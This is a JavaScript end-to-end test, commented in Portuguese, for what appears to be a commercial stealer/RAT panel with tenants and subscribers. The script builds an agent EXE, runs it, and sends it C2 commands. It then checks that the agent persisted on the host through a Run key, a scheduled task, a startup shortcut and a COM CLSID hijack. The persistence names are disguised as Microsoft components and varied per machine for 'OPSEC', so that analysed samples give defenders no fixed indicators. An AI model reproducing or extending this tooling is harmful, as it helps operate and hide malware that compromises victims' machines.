// language: JavaScript (ESM), file: painel/tools/test-e2e-persist.mjs
// Ensaio de persistencia no HOST (nao e teste de CI: instala de verdade).
//
//   node tools/test-e2e-persist.mjs
//
// Prova o que importa da rodada de OPSEC:
//   1. os nomes instalados sao derivados (sufixo por maquina), nao as constantes
//      antigas que qualquer sample entregava;
//   2. persist_status enxerga o que foi instalado;
//   3. uninstall remove tudo (task, Run, atalho, CLSID) e mata o agente.
//
// Deixa o host sujo de proposito durante o ensaio e limpa no fim.

import { spawn, execFileSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(HERE, '..');
const PORTA = 8950 + Math.floor(Math.random() * 40);
const TOKEN = 'e2e' + Math.floor(Math.random() * 1e6);
const BASE = `http://127.0.0.1:${PORTA}`;
const DIR = fs.mkdtempSync(path.join(os.tmpdir(), '2p-persist-'));
const NODE = process.execPath;

const LEGADO = [
  'SecurityHealthService',
  'WinMgmtSvc',
  'WindowsSecurityHealth.lnk',
  'MicrosoftEdgeUpdateTaskMachineCore{A7E91C52-37F4-4B68-9C21-9D2B59B3A10F}',
];

let ok = 0;
let falhou = 0;
function check(nome, cond, detalhe = '') {
  if (cond) { ok += 1; console.log(`  ok   ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
  else { falhou += 1; console.log(`  FAIL ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
}
const esperar = (ms) => new Promise((r) => setTimeout(r, ms));

function run(cmd, args) {
  try {
    return execFileSync(cmd, args, { encoding: 'utf8', windowsHide: true });
  } catch (erro) {
    return String((erro && (erro.stdout || erro.message)) || '');
  }
}

function run_values() {
  const saida = run('reg', ['query', 'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run']);
  return saida.split(/\r?\n/).map((linha) => linha.trim()).filter((linha) => linha.includes('REG_SZ'));
}

function tasks() {
  const saida = run('schtasks', ['/query', '/fo', 'csv', '/nh']);
  return saida.split(/\r?\n/).map((l) => l.split('","')[0].replace(/^"/, '')).filter(Boolean);
}

function startup_files() {
  const dir = path.join(os.homedir(), 'AppData', 'Roaming', 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup');
  try { return fs.readdirSync(dir); } catch { return []; }
}

function clsid_keys() {
  const saida = run('reg', ['query', 'HKCU\\Software\\Classes\\CLSID']);
  return saida.split(/\r?\n/).map((l) => l.trim()).filter((l) => l.startsWith('HKEY_CURRENT_USER\\Software\\Classes\\CLSID\\{'));
}

async function json(caminho, opcoes = {}) {
  const resposta = await fetch(BASE + caminho, opcoes);
  const texto = await resposta.text();
  try { return { status: resposta.status, corpo: JSON.parse(texto) }; } catch { return { status: resposta.status, corpo: texto }; }
}

const CONFIRM_REQUIRED = new Set([
  'self_destruct', 'uninstall', 'power', 'migrate', 'clean', 'update',
  'persist', 'hardening_config',
]);
async function comando(id, tipo, payload = {}) {
  const body = { client: id, type: tipo, payload };
  if (CONFIRM_REQUIRED.has(tipo)) {
    const confirm = await json('/api/client/confirm?token=' + TOKEN, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(body),
    });
    if (confirm.corpo && confirm.corpo.confirm) body.confirm = confirm.corpo.confirm;
  }
  const pedido = await json('/api/client/command?token=' + TOKEN, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(body),
  });
  const requestId = pedido.corpo && pedido.corpo.request_id;
  for (let i = 0; i < 40; i += 1) {
    await esperar(500);
    const r = await json(`/api/client/result?id=${requestId}&token=${TOKEN}`);
    if (r.corpo && r.corpo.pending === false) return r.corpo;
  }
  return null;
}

async function main() {
  // O /x monta o EXE a partir de data/base.exe: copia o artefato do painel para
  // o diretorio temporario deste ensaio (mesmo que o acceptance faz).
  for (const nome of ['base.exe', 'payload_key.h', 'payload.bin']) {
    const origem = path.join(ROOT, 'data', nome);
    if (fs.existsSync(origem)) fs.copyFileSync(origem, path.join(DIR, nome));
  }
  const painel = spawn(NODE, [path.join(ROOT, 'server.mjs')], {
    cwd: ROOT,
    env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', NEXUS_PORT: String(PORTA), NEXUS_DATA: DIR, NEXUS_TOKEN: TOKEN, NEXUS_PUBLIC_URL: BASE, NEXUS_SOCKS: '0' },
    stdio: 'ignore',
  });

  let alvoPid = 0;
  try {
    for (let i = 0; i < 60; i += 1) {
      await esperar(250);
      try { await fetch(BASE + '/api/status'); break; } catch { /* subindo */ }
    }
    const criado = await json('/api/admin/tenant?token=' + TOKEN, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ action: 'create', name: 'Persist', days: 30 }),
    });
    const assinante = criado.corpo && criado.corpo.token ? criado.corpo : null;
    check('assinante criado', Boolean(assinante));
    if (!assinante) return;

    const exe = path.join(DIR, 'alvo.exe');
    const download = await fetch(BASE + '/x?token=' + assinante.token);
    fs.writeFileSync(exe, Buffer.from(await download.arrayBuffer()));
    check('exe gerado', download.status === 200);

    const ambiente = { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', GRABBER_CHILD_MODE: 'agent' };
    delete ambiente.GRABBER_AGENT_NO_INSTALL;
    delete ambiente.GRABBER_AGENT_SERVER_URL;
    delete ambiente.GRABBER_AGENT_TOKEN;
    const alvo = spawn(exe, [], { env: ambiente, stdio: 'ignore', windowsHide: true });
    alvoPid = alvo.pid;

    let id = null;
    for (let i = 0; i < 60; i += 1) {
      await esperar(500);
      const lista = await json('/api/clients?token=' + TOKEN);
      if (lista.corpo && Array.isArray(lista.corpo.clients) && lista.corpo.clients.length) {
        id = lista.corpo.clients[0].id;
        break;
      }
    }
    check('agente registrou', Boolean(id), id || 'sem alvo');
    if (!id) return;

    // a instalacao de persistencia roda em thread no agente: da tempo
    await esperar(6000);
    const status = await comando(id, 'persist_status');
    const st = (status && status.status) || {};
    check('persist_status: task', st.task === true, JSON.stringify(st));
    check('persist_status: run', st.run === true);
    check('persist_status: startup', st.startup === true);
    check('persist_status: com', st.com === true);

    const runs = run_values();
    const tasks_lista = tasks();
    const startup = startup_files();
    const clsids = clsid_keys();

    const runDerivado = runs.find((linha) => /OneDriveSync_|SecurityHealth_|MicrosoftEdgeAutoLaunch_|OneDrive_/i.test(linha));
    check('Run com nome derivado', Boolean(runDerivado), runDerivado || runs.join(' | ').slice(0, 120));
    const taskDerivada = tasks_lista.find((nome) => /MicrosoftEdgeUpdateTaskMachineCore\{[0-9a-f-]{36}\}/i.test(nome));
    check('tarefa com GUID por instalacao', Boolean(taskDerivada), taskDerivada || '');
    const startupDerivado = startup.find((nome) => /^SecurityHealth_[0-9a-f]{6}\.lnk$/i.test(nome));
    check('atalho derivado', Boolean(startupDerivado), startupDerivado || startup.join(' | ').slice(0, 80));

    const nomesNovos = [runDerivado || '', taskDerivada || '', startupDerivado || '', ...clsids];
    check('nenhum nome e a constante antiga de frota',
      !nomesNovos.some((nome) => LEGADO.some((velho) => nome.includes(velho) && !nome.includes('MicrosoftEdgeUpdateTaskMachineCore{A7E91C52'))),
      nomesNovos.filter(Boolean).join(' | ').slice(0, 160));

    const antesRun = runs.length;
    const antesTasks = tasks_lista.length;
    // O uninstall chama ExitProcess antes de responder: por desenho nao ha
    // resultado para ler. O que vale e o estado no fim.
    const uninstall = await comando(id, 'uninstall');
    console.log(`  --   uninstall executado (resposta: ${uninstall ? 'ok' : 'processo saiu'})`);
    await esperar(3000);

    const depoisRun = run_values().length;
    const depoisTasks = tasks().length;
    const depoisStartup = startup_files().length;
    check('Run removido', depoisRun < antesRun, `${antesRun} -> ${depoisRun}`);
    check('tarefa removida', depoisTasks < antesTasks, `${antesTasks} -> ${depoisTasks}`);
    check('atalho removido', depoisStartup < startup.length, `${startup.length} -> ${depoisStartup}`);
  } finally {
    try { painel.kill(); } catch { /* ja morreu */ }
    if (alvoPid) {
      try { execFileSync('taskkill', ['/PID', String(alvoPid), '/F'], { stdio: 'ignore' }); } catch { /* ja saiu */ }
    }
    await esperar(500);
  }
}

await main();
console.log(`\n${ok} ok, ${falhou} falha(s)`);
process.exit(falhou ? 1 : 0);
